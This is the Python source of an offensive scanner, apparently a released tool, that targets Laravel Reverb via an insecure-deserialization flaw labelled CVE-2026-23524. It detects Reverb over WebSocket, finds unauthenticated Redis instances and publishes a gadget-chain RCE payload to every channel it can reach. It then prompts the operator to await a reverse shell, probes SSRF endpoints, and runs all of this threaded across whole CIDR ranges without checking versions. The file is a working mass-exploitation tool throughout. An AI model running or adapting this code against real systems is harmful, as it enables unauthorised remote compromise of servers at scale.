"""
Reverb Exploit Scanner - CVE-2026-23524
Brutal approach: Detect -> Exploit -> Get Shell
Philosophy: "Shoot first, ask questions later"
"""

import requests
import socket
import json
import sys
import threading
import time
import redis
import ipaddress
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import Fore, Style, init
from urllib.parse import urlparse
from core.payload_generator import PayloadGenerator

init(autoreset=True)

# Stats tracking
stats = {"total": 0, "reverb_detected": 0, "redis_open": 0, "exploited": 0, "failed": 0}
stats_lock = threading.Lock()


class ReverbExploitScanner:
    """
    Aggressive scanner that attempts immediate exploitation
    No time wasted on version checking - if Reverb exists, we exploit
    """
    
    def __init__(self, verbose=False, debug=False):
        self.verbose = verbose
        self.debug = debug
        self.exploited_targets = []
        self.redis_accessible = []
        self.payload_gen = PayloadGenerator(verbose, debug)
    
    def print_banner(self):
        print(f"{Fore.RED}{Style.BRIGHT}")
        print("================================================================")
        print("    CVE-2026-23524 REVERB EXPLOIT SCANNER                     ")
        print("         Persephrak CyberSecurity Team                        ")
        print("================================================================")
        print("  Laravel Reverb Insecure Deserialization RCE                ")
        print("  Philosophy: Detect -> Exploit -> Get Shell                 ")
        print("  No version checking - Reverb = Vulnerable until proven safe")
        print("================================================================")
        print(f"{Style.RESET_ALL}\n")
    
    def log(self, message, level="info"):
        """Brutal logging - no unnecessary symbols"""
        colors = {
            "info": Fore.CYAN,
            "success": Fore.GREEN,
            "warning": Fore.YELLOW,
            "error": Fore.RED,
            "critical": Fore.RED + Style.BRIGHT,
            "exploit": Fore.MAGENTA + Style.BRIGHT
        }
        symbols = {
            "info": "[→]",
            "success": "[✓]",
            "warning": "[!]",
            "error": "[✗]",
            "critical": "[!!!]",
            "exploit": "[⚡]"
        }
        
        if level == "debug" and not self.debug:
            return
        
        print(f"{colors.get(level, Fore.WHITE)}{symbols.get(level, '[?]')} {message}{Style.RESET_ALL}")
    
    def check_websocket_reverb(self, host, port=8080, timeout=3):
        """
        Phase 1: Presence Detection
        Send WebSocket upgrade request to detect Reverb/Ratchet
        """
        try:
            url = f"http://{host}:{port}/app/reverb"
            headers = {
                "Upgrade": "websocket",
                "Connection": "Upgrade",
                "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                "Sec-WebSocket-Version": "13",
                "Sec-WebSocket-Protocol": "pusher-protocol-7"
            }
            
            response = requests.get(url, headers=headers, timeout=timeout, allow_redirects=False)
            
            # Check for Ratchet/Reverb indicators
            server_header = response.headers.get("Server", "").lower()
            x_powered = response.headers.get("X-Powered-By", "").lower()
            
            if "ratchet" in server_header or "ratchet" in x_powered:
                self.log(f"Reverb/Ratchet detected on {host}:{port}", "success")
                return True
            
            # Check response body for Reverb indicators
            if "pusher" in response.text.lower() or "reverb" in response.text.lower():
                self.log(f"Reverb detected via response body on {host}:{port}", "success")
                return True
                
        except Exception as e:
            if self.debug:
                self.log(f"WebSocket check failed: {e}", "debug")
        
        return False
    
    def discover_redis(self, host, ports=[6379, 6380, 6381], timeout=2):
        """
        Phase 2: Redis Discovery
        Scan common Redis ports and test connectivity
        Returns list of accessible Redis instances
        """
        accessible = []
        
        for port in ports:
            try:
                r = redis.Redis(host=host, port=port, socket_connect_timeout=timeout, decode_responses=False)
                r.ping()
                
                # Get Redis info for additional intel
                info = r.info()
                version = info.get('redis_version', 'unknown')
                
                self.log(f"Redis OPEN on {host}:{port} (v{version})", "critical")
                accessible.append({"host": host, "port": port, "client": r, "version": version})
                
                with stats_lock:
                    stats["redis_open"] += 1
                    
            except redis.AuthenticationError:
                self.log(f"Redis on {host}:{port} requires authentication", "warning")
            except Exception:
                pass  # Port closed or unreachable
        
        return accessible
    
    def find_reverb_channels(self, redis_client):
        """
        Enumerate Reverb PubSub channels
        Returns list of channels matching Reverb patterns
        """
        try:
            # Get all active channels
            channels = redis_client.pubsub_channels()
            
            if channels:
                if isinstance(channels[0], bytes):
                    channels = [ch.decode('utf-8') for ch in channels]
                
                # Filter Reverb-related channels
                reverb_patterns = ['reverb:', 'laravel_', 'presence-', 'private-', 'public-']
                reverb_channels = [
                    ch for ch in channels 
                    if any(pattern in ch for pattern in reverb_patterns)
                ]
                
                if reverb_channels:
                    self.log(f"Found {len(reverb_channels)} Reverb channels", "success")
                    for ch in reverb_channels[:5]:  # Show first 5
                        self.log(f"  └─ {ch}", "info")
                    return reverb_channels
            
            # If no active channels, try common defaults
            default_channels = [
                'reverb:server:main',
                'reverb:events',
                'laravel_database_reverb',
                'private-channel',
                'presence-channel'
            ]
            
            self.log("No active channels - using defaults", "warning")
            return default_channels
            
        except Exception as e:
            self.log(f"Channel enumeration failed: {e}", "error")
            return ['reverb:server:main']  # Fallback
    
    def attempt_exploitation(self, host, redis_instances, payload=None):
        """
        Phase 3: EXPLOIT!
        Publish payload to Redis channels and attempt RCE
        """
        if not redis_instances:
            self.log(f"No Redis access on {host} - SSRF fallback needed", "warning")
            return False
        
        # Generate payload using gadget chains
        if not payload:
            self.log("Generating RCE payload with Laravel/RCE1 chain", "info")
            payload = self.payload_gen.generate_test_payload(chain="rce1", encode=False)
            if not payload:
                self.log("Payload generation failed", "error")
                return False
        
        exploited = False
        
        for redis_inst in redis_instances:
            try:
                client = redis_inst['client']
                port = redis_inst['port']
                
                # Find Reverb channels
                channels = self.find_reverb_channels(client)
                
                # Publish payload to all channels
                for channel in channels:
                    try:
                        subscribers = client.publish(channel, payload)
                        
                        if subscribers > 0:
                            self.log(f"Payload delivered to {channel} ({subscribers} subscribers)", "exploit")
                            exploited = True
                        else:
                            self.log(f"Channel {channel} has no subscribers", "warning")
                            
                    except Exception as e:
                        self.log(f"Publish to {channel} failed: {e}", "error")
                
                if exploited:
                    self.exploited_targets.append(f"{host}:{port}")
                    with stats_lock:
                        stats["exploited"] += 1
                    
                    self.log(f"EXPLOITATION SUCCESSFUL: {host}:{port}", "critical")
                    self.log("Check for reverse shell connection!", "critical")
                    return True
                    
            except Exception as e:
                self.log(f"Exploitation failed: {e}", "error")
        
        return exploited
    
    def find_ssrf_endpoints(self, host, port=80):
        """
        Find potential SSRF endpoints for Redis access via Gopher
        Will be used when Redis is not directly accessible
        """
        # Common Laravel endpoints that might be vulnerable to SSRF
        ssrf_candidates = [
            '/api/webhook',
            '/api/import',
            '/api/fetch',
            '/admin/url-preview',
            '/api/proxy',
            '/tools/curl',
            '/debug/fetch'
        ]
        
        found = []
        for endpoint in ssrf_candidates:
            try:
                url = f"http://{host}:{port}{endpoint}"
                response = requests.get(url, timeout=2)
                
                if response.status_code != 404:
                    found.append(endpoint)
                    self.log(f"Potential SSRF endpoint: {endpoint}", "warning")
            except:
                pass
        
        return found
    
    def scan_and_exploit(self, target, reverb_port=8080, redis_ports=[6379]):
        """
        Main exploitation chain: Detect → Exploit → Report
        """
        self.log(f"Attacking target: {target}", "info")
        
        with stats_lock:
            stats["total"] += 1
        
        # Phase 1: Detect Reverb
        reverb_detected = self.check_websocket_reverb(target, reverb_port)
        
        if reverb_detected:
            with stats_lock:
                stats["reverb_detected"] += 1
            
            # Phase 2: Discover Redis
            self.log(f"Scanning Redis ports on {target}...", "info")
            redis_instances = self.discover_redis(target, redis_ports)
            
            if redis_instances:
                # Phase 3: EXPLOIT!
                self.log(f"Initiating exploitation on {target}", "exploit")
                success = self.attempt_exploitation(target, redis_instances)
                
                if success:
                    return {"status": "EXPLOITED", "target": target, "redis": redis_instances}
                else:
                    return {"status": "FAILED", "target": target, "reason": "Payload delivery failed"}
            else:
                # Fallback: Try SSRF
                self.log(f"Redis not accessible - searching for SSRF vectors", "warning")
                ssrf_endpoints = self.find_ssrf_endpoints(target)
                
                if ssrf_endpoints:
                    return {"status": "SSRF_FOUND", "target": target, "endpoints": ssrf_endpoints}
                else:
                    return {"status": "FAILED", "target": target, "reason": "No Redis access, no SSRF"}
        else:
            with stats_lock:
                stats["failed"] += 1
            return {"status": "NOT_REVERB", "target": target}
    
    def print_stats(self):
        """Display final statistics"""
        print(f"\n{Fore.YELLOW}{'='*60}")
        print(f"{Fore.CYAN}SCAN RESULTS:")
        print(f"{Fore.YELLOW}{'='*60}")
        print(f"{Fore.WHITE}Total targets:      {stats['total']}")
        print(f"{Fore.GREEN}Reverb detected:    {stats['reverb_detected']}")
        print(f"{Fore.MAGENTA}Redis accessible:   {stats['redis_open']}")
        print(f"{Fore.RED}{Style.BRIGHT}EXPLOITED:          {stats['exploited']}")
        print(f"{Fore.RED}Failed:             {stats['failed']}")
        print(f"{Fore.YELLOW}{'='*60}{Style.RESET_ALL}\n")
        
        if self.exploited_targets:
            print(f"{Fore.RED}{Style.BRIGHT}[!!!] EXPLOITED TARGETS:")
            for target in self.exploited_targets:
                print(f"      → {target}")
            print(f"{Style.RESET_ALL}")
    
    def parse_targets(self, target_input):
        """
        Parse target input - supports single IPs, CIDR ranges, comma-separated
        
        Args:
            target_input: IP, CIDR range, or comma-separated IPs
        
        Returns:
            list: List of target IPs
        """
        targets = []
        
        # Handle comma-separated targets
        if ',' in target_input:
            parts = target_input.split(',')
            for part in parts:
                targets.extend(self.parse_targets(part.strip()))
            return targets
        
        # Handle CIDR range
        if '/' in target_input:
            try:
                network = ipaddress.ip_network(target_input, strict=False)
                targets = [str(ip) for ip in network.hosts()]
                self.log(f"Parsed CIDR {target_input}: {len(targets)} hosts", "info")
            except ValueError as e:
                self.log(f"Invalid CIDR range: {e}", "error")
        else:
            # Single IP or hostname
            targets = [target_input]
        
        return targets
    
    def load_targets_from_file(self, filepath):
        """
        Load targets from file (one per line)
        
        Args:
            filepath: Path to file containing targets
        
        Returns:
            list: List of target hostnames/IPs
        """
        targets = []
        
        try:
            with open(filepath, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    
                    # Skip empty lines and comments
                    if not line or line.startswith('#'):
                        continue
                    
                    # Remove protocol if present
                    if line.startswith('http://'):
                        line = line[7:]
                    elif line.startswith('https://'):
                        line = line[8:]
                    
                    # Remove path if present
                    if '/' in line:
                        line = line.split('/')[0]
                    
                    # Remove port if present (we'll use default)
                    if ':' in line and not line.count(':') > 1:  # Not IPv6
                        line = line.split(':')[0]
                    
                    targets.append(line)
            
            self.log(f"Loaded {len(targets)} targets from {filepath}", "success")
            return targets
            
        except FileNotFoundError:
            self.log(f"File not found: {filepath}", "error")
            return []
        except Exception as e:
            self.log(f"Error reading file: {e}", "error")
            return []
    
    def scan_multiple_targets(self, targets, reverb_port=8080, redis_ports=[6379], threads=10):
        """
        Scan and exploit multiple targets in parallel
        
        Args:
            targets: List of target IPs/hostnames
            reverb_port: Reverb WebSocket port
            redis_ports: List of Redis ports to scan
            threads: Number of concurrent threads
        
        Returns:
            dict: Results summary
        """
        total_targets = len(targets)
        self.log(f"Starting scan of {total_targets} targets with {threads} threads", "info")
        
        results = {
            "exploited": [],
            "reverb_found": [],
            "redis_found": [],
            "failed": []
        }
        
        # Progress tracking
        completed = 0
        
        def scan_wrapper(target):
            nonlocal completed
            result = self.scan_and_exploit(target, reverb_port, redis_ports)
            
            with stats_lock:
                completed += 1
            
            # Print progress
            if self.verbose:
                progress = (completed / total_targets) * 100
                self.log(f"Progress: {completed}/{total_targets} ({progress:.1f}%)", "info")
            
            return result
        
        # Parallel scanning with thread pool
        with ThreadPoolExecutor(max_workers=threads) as executor:
            future_to_target = {executor.submit(scan_wrapper, target): target for target in targets}
            
            for future in as_completed(future_to_target):
                target = future_to_target[future]
                try:
                    result = future.result()
                    
                    if result['status'] == 'EXPLOITED':
                        results['exploited'].append(target)
                    elif result['status'] == 'SSRF_FOUND':
                        results['reverb_found'].append(target)
                    else:
                        results['failed'].append(target)
                        
                except Exception as e:
                    self.log(f"Exception scanning {target}: {e}", "error")
                    results['failed'].append(target)
        
        return results
    
    def run(self, args):
        """Main entry point"""
        self.print_banner()
        
        # Multi-target mode (file input)
        if args.file:
            targets = self.load_targets_from_file(args.file)
            if not targets:
                self.log("No valid targets in file", "error")
                return
            
            results = self.scan_multiple_targets(
                targets,
                args.port,
                [args.redis_port] if hasattr(args, 'redis_port') else [6379],
                args.threads if hasattr(args, 'threads') else 10
            )
            
            # Display multi-target results
            self.log(f"\nMulti-target scan complete", "success")
            self.log(f"Exploited: {len(results['exploited'])}", "critical")
            self.log(f"Reverb found: {len(results['reverb_found'])}", "warning")
            self.log(f"Failed: {len(results['failed'])}", "info")
            
            # Save results to file if specified
            if args.output:
                self.save_results(results, args.output)
            
            self.print_stats()
            return
        
        # Multi-target mode (CIDR range)
        if args.range:
            targets = self.parse_targets(args.range)
            if not targets:
                self.log("No valid targets in range", "error")
                return
            
            results = self.scan_multiple_targets(
                targets,
                args.port,
                [args.redis_port] if hasattr(args, 'redis_port') else [6379],
                args.threads if hasattr(args, 'threads') else 10
            )
            
            # Display multi-target results
            self.log(f"\nMulti-target scan complete", "success")
            self.log(f"Exploited: {len(results['exploited'])}", "critical")
            self.log(f"Reverb found: {len(results['reverb_found'])}", "warning")
            self.log(f"Failed: {len(results['failed'])}", "info")
            
            # Save results to file if specified
            if args.output:
                self.save_results(results, args.output)
            
            self.print_stats()
            return
        
        # Single target mode
        if not args.target:
            self.log("No target specified (-t/--target or -r/--range)", "error")
            return
        
        # Single target scan
        result = self.scan_and_exploit(
            args.target,
            args.port,
            [args.redis_port] if hasattr(args, 'redis_port') else [6379]
        )
        
        # Display result
        if result['status'] == 'EXPLOITED':
            self.log(f"TARGET COMPROMISED: {args.target}", "critical")
        elif result['status'] == 'SSRF_FOUND':
            self.log(f"SSRF vectors found - manual exploitation required", "warning")
        elif result['status'] == 'NOT_REVERB':
            self.log(f"Reverb not detected on {args.target}", "error")
        else:
            self.log(f"Exploitation failed: {result.get('reason', 'Unknown')}", "error")
        
        self.print_stats()    
    def save_results(self, results, output_file):
        """
        Save scan results to file
        
        Args:
            results: Results dictionary from scan
            output_file: Output file path
        """
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                f.write("=" * 60 + "\n")
                f.write("REVERBPWN SCAN RESULTS\n")
                f.write("=" * 60 + "\n\n")
                
                f.write(f"Total Scanned: {stats['total']}\n")
                f.write(f"Reverb Detected: {stats['reverb_detected']}\n")
                f.write(f"Redis Open: {stats['redis_open']}\n")
                f.write(f"Exploited: {stats['exploited']}\n")
                f.write(f"Failed: {stats['failed']}\n\n")
                
                if results['exploited']:
                    f.write("=" * 60 + "\n")
                    f.write("EXPLOITED TARGETS:\n")
                    f.write("=" * 60 + "\n")
                    for target in results['exploited']:
                        f.write(f"[PWNED] {target}\n")
                    f.write("\n")
                
                if results['reverb_found']:
                    f.write("=" * 60 + "\n")
                    f.write("REVERB DETECTED (SSRF/Manual):\n")
                    f.write("=" * 60 + "\n")
                    for target in results['reverb_found']:
                        f.write(f"[FOUND] {target}\n")
                    f.write("\n")
            
            self.log(f"Results saved to {output_file}", "success")
            
        except Exception as e:
            self.log(f"Failed to save results: {e}", "error")